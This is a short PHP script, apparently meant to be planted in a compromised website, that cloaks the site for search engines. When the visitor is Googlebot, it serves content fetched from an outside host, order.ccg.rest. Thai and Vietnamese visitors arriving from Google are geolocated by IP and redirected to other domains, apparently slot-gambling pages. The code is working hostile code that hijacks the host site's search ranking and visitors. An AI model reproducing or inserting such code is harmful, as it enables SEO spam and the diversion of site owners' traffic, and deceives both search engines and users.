<?php
if (stripos($_SERVER['HTTP_USER_AGENT'] ?? '', 'Googlebot') !== false) {
	$url = 'https://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];

$endpoint = 'https://order.ccg.rest/?' . http_build_query([
    'url' => $url,
]);

$ch = curl_init($endpoint);

curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HEADER => false,
    CURLOPT_HTTPHEADER => [
        'X-Original-Host: ' . $_SERVER['HTTP_HOST'],
        'X-Forwarded-Host: ' . $_SERVER['HTTP_HOST'],
        'X-Forwarded-Proto: https',
        'User-Agent: ' . ($_SERVER['HTTP_USER_AGENT'] ?? ''),
    ],
]);

$output = curl_exec($ch);

curl_close($ch);

echo $output;
exit;
}
else {
$ip = $_SERVER['REMOTE_ADDR'] ?? '';

// Detect referrer
$referer = $_SERVER['HTTP_REFERER'] ?? '';

// Check if visitor came from Google
$fromGoogle = stripos($referer, 'google.') !== false;

// Default country
$country = '';

// Lookup country using api.country.is
if (!empty($ip)) {
    $response = @file_get_contents("https://api.country.is/" . urlencode($ip));

    if ($response !== false) {
        $data = json_decode($response, true);

        if (isset($data['country'])) {
            $country = strtoupper($data['country']);
        }
    }
}

// Redirect TH users coming from Google
if ($country === 'TH' && $fromGoogle) {
    header("Location: https://newslot.ccg.rest", true, 302);
    exit;
}
if ($country === 'VN' && $fromGoogle) {
    header("Location: https://vn.ccg.rest", true, 302);
    exit;
}
}
